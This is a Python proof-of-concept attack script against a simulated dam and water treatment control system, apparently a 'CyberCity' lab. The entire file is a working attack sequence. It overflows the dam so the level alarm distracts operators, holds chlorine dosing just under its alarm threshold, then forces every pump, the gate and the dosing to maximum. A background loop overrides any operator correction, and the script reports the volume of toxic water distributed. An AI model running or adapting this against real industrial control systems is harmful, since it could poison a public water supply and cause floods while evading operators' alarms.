#!/usr/bin/env python3
import argparse
import threading
import time

from dam_lib import DamClient, reset_system

GATE_REG = 3
DOSING_REG = 4
OUTFLOW_REG = 2
LEVEL_REG = 0
OVERFLOW_COIL = 4
CHEM_COIL = 5
INTAKE_COIL = 1
CHEMICAL_COIL = 2
DISTRIBUTION_COIL = 3
DOSING_NOMINAL = 250
DOSING_SUBTHRESHOLD = 700
GATE_MAX = 10000

HELD_ACTUATORS = {
    "gate":              ("reg", GATE_REG),
    "intake_pump":       ("coil", INTAKE_COIL),
    "chemical_pump":     ("coil", CHEMICAL_COIL),
    "distribution_pump": ("coil", DISTRIBUTION_COIL),
    "chlorine_dosing":   ("reg", DOSING_REG),
}


class HeldActuators:

    def __init__(self, client, actuators, interval=1.0):
        self._client = client
        self._actuators = actuators
        self._interval = interval
        self._desired = {}
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._loop, daemon=True)

    def __enter__(self):
        self._thread.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        self._thread.join(timeout=self._interval + 1)

    def _write(self, name, value):
        kind, addr = self._actuators[name]
        if kind == "reg":
            self._client.write_reg(addr, int(value))
        else:
            self._client.write_coil(addr, bool(value))

    def _read(self, name):
        kind, addr = self._actuators[name]
        if kind == "reg":
            return self._client.read_reg(addr)
        val = self._client.read_coil(addr)
        return None if val is None else int(val)

    def set(self, name, value):
        if name not in self._actuators:
            raise KeyError(f"unknown actuator: {name}")
        with self._lock:
            self._desired[name] = value
        self._write(name, value)
        print(f"  [hold] {name} := {value} (now maintained)")

    def release(self, name):
        with self._lock:
            self._desired.pop(name, None)
        print(f"  [hold] {name} released")

    def _loop(self):
        while not self._stop.wait(self._interval):
            with self._lock:
                items = list(self._desired.items())
            for name, want in items:
                got = self._read(name)
                if got is None:
                    continue
                want_cmp = int(bool(want)) if self._actuators[name][0] == "coil" else int(want)
                if got != want_cmp:
                    print(f"  [hold] drift on {name}: read {got}, re-asserting {want_cmp}")
                    self._write(name, want)


def snapshot(client, label):
    regs = client.read_regs(0, 9)
    coils = client.read_coils(0, 9)
    print(f"[{label}] level={regs[LEVEL_REG]} outflow={regs[OUTFLOW_REG]} "
          f"level_alarm={int(coils[OVERFLOW_COIL])} chemical_alarm={int(coils[CHEM_COIL])}")
    return regs, coils


def phase_accumulate(client, held, dose_sub, normal_gate, normal_distribution,
                     fill_lever, poll=3.0):
    print("\n=== Phase A : accumulation + diversion ===")
    print("  gate closed to overflow the dam (loud alarm = distraction); "
          "chlorine held just below its own alarm.")
    held.set("chlorine_dosing", dose_sub)
    if fill_lever == "gate":
        held.set("gate", 0)
    else:
        held.set("gate", normal_gate)
        held.set("distribution_pump", normal_distribution)
        if fill_lever == "intake":
            held.set("intake_pump", True)
    t0 = time.monotonic()
    try:
        while True:
            level = client.read_reg(LEVEL_REG)
            lvl_alarm = client.read_coil(OVERFLOW_COIL)
            chem_alarm = client.read_coil(CHEM_COIL)
            print(f"  t={time.monotonic()-t0:5.0f}s  level={level}  "
                  f"level_alarm={int(lvl_alarm)}  chemical_alarm={int(chem_alarm)}")
            if chem_alarm:
                print("  [!] chemical alarm fired during accumulation: dosing too high, "
                      "lower --dose-sub.")
            if lvl_alarm:
                print("  -> OVERFLOW reached. Transitioning to the release.")
                return
            time.sleep(poll)
    except KeyboardInterrupt:
        print("\n  -> manual skip: forcing the release now.")


def phase_release(client, held, dose_max, gate_open, poll=1.0):
    print("\n=== Phase B : release - everything to max, runs until Ctrl-C ===")
    held.set("gate", gate_open)
    held.set("intake_pump", True)
    held.set("chemical_pump", True)
    held.set("distribution_pump", True)
    held.set("chlorine_dosing", dose_max)
    t0 = time.monotonic()
    distributed = 0.0
    peak_outflow = 0
    prev_t = t0
    alarm_time = None
    try:
        while True:
            now = time.monotonic()
            outflow = client.read_reg(OUTFLOW_REG)
            alarm = client.read_coil(CHEM_COIL)
            dt = now - prev_t
            distributed += (outflow / 100.0) * dt
            peak_outflow = max(peak_outflow, outflow)
            prev_t = now
            if alarm and alarm_time is None:
                alarm_time = now - t0
                print(f"  [!] chemical alarm triggered at t={alarm_time:.1f}s")
            print(f"  t={now-t0:6.1f}s  outflow={outflow}  "
                  f"distributed_volume~={distributed:9.1f}  chemical_alarm={int(alarm)}")
            time.sleep(poll)
    except KeyboardInterrupt:
        print("\n  -> stop requested (Ctrl-C). Ending release.")
    return alarm_time, distributed, peak_outflow


def phase_cleanup(client, watch=30):
    print("\n=== Cleanup (return to nominal dosing) ===")
    client.write_reg(DOSING_REG, DOSING_NOMINAL)
    t0 = time.monotonic()
    while time.monotonic() - t0 < watch:
        alarm = client.read_coil(CHEM_COIL)
        print(f"  t={time.monotonic()-t0:4.0f}s  chemical_alarm={int(alarm)}")
        if not alarm:
            print(f"  -> alarm cleared on its own at t={time.monotonic()-t0:.0f}s.")
            return
        time.sleep(3)
    print("  -> alarm still active at the end of the observation window.")


def main():
    parser = argparse.ArgumentParser(description="Orchestrated worst-case PoC (CyberCity Dam lab)")
    parser.add_argument("--no-accumulate", action="store_true",
                        help="skip phase A, go straight to the release")
    parser.add_argument("--fill-lever", choices=("gate", "intake", "natural"), default="gate",
                        help="how to fill the dam in phase A (default: close the gate fully -> overflow + diversion)")
    parser.add_argument("--dose-sub", type=int, default=DOSING_SUBTHRESHOLD,
                        help="dosing held below the alarm during accumulation (raw)")
    parser.add_argument("--dose-max", type=int, default=5000, help="max dosing setpoint (raw)")
    parser.add_argument("--gate-open", type=int, default=GATE_MAX,
                        help="raw gate value held during the release (default: max opening)")
    parser.add_argument("--hold-interval", type=float, default=1.0,
                        help="re-assertion interval for held actuators (s)")
    parser.add_argument("--cleanup", action="store_true",
                        help="restore nominal dosing after the release (characterization)")
    parser.add_argument("--final-reset", action="store_true",
                        help="reset the lab at the end of the scenario")
    args = parser.parse_args()

    with DamClient() as client:
        print("=== Phase 0 : baseline ===")
        reset_system()
        regs, coils = snapshot(client, "baseline")
        normal_gate = regs[GATE_REG]
        normal_distribution = bool(coils[DISTRIBUTION_COIL])

        with HeldActuators(client, HELD_ACTUATORS, interval=args.hold_interval) as held:
            if not args.no_accumulate:
                phase_accumulate(client, held, args.dose_sub, normal_gate,
                                 normal_distribution, args.fill_lever)

            alarm_time, distributed, peak_outflow = phase_release(
                client, held, args.dose_max, args.gate_open)

            if args.cleanup:
                phase_cleanup(client)

            print("\n=== Report ===")
            print(f"  Chemical alarm delay from the start of the release : "
                  f"{alarm_time:.1f}s" if alarm_time else "  Chemical alarm not triggered")
            print(f"  Peak outflow during the release : {peak_outflow} ({peak_outflow/100:.1f})")
            print(f"  Distributed volume (proxy) in toxic state : ~{distributed:.0f}")
            print("  Point of no return : the water distributed during the release is unrecoverable,")
            print("  regardless of the reset or the alarm clearing.")

        if args.final_reset:
            reset_system()
            print("\n[*] Lab reset.")
        else:
            print("\n[*] Lab left as-is (post-release). Manual reset : "
                  "curl -X POST http://localhost:8000/api/reset")


if __name__ == "__main__":
    main()
